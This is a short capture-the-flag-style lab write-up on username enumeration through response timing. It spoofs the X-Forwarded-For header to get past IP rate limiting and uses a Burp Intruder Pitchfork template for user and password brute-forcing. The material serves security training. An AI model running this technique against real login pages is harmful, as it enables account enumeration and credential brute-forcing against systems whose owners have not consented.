[Italiano](../../authentication-session/05-username-enumeration-response-timing.md) · **English**

# Lab 05 — Username Enumeration via Response Timing

> **Module:** Authentication & Session (Practitioner) · **Time:** 6 min · **Technique:** `X-Forwarded-For` + Timing

## Summary

1. The IP block trusts the first address in the `X-Forwarded-For` header.
2. In Burp Intruder, **Pitchfork** rotates the last IP octet sequentially to bypass the limit.
3. Once a username shows an anomalous delay (higher ms), rerun **Pitchfork** over the password list.

## Flow & Intruder

```text
[1. User Enum]   Pitchfork(seq IP, user list) --> ms > baseline
[2. Brute-Force] Pitchfork(seq IP, pass list) --> 302 / Length delta
```

| Phase | Type | Set 1 (IP) | Set 2 | Signal |
| --- | --- | --- | --- | --- |
| 1. User enum | `Pitchfork` | `Numbers` (1-N) | User list | ms > baseline |
| 2. Pass brute | `Pitchfork` | `Numbers` (1-N) | Pass list | `302` / `Length` |

## Request (Sanitized)

```http
POST /login HTTP/1.1
Host: <TARGET_IN_SCOPE>
X-Forwarded-For: 192.0.2.§1§
Content-Type: application/x-www-form-urlencoded

username=§user§&password=§pass§
```

## Field Notes

* **Anti-jitter:** confirm the spike in Repeater (3 sends or a long password).
* **IP range:** past 254 attempts, rotate the 3rd octet or use Python stdlib.
* **Real targets:** only works if the server trusts the leftmost IP (`split(',')[0]`).

[Back to main index](../../README.en.md)
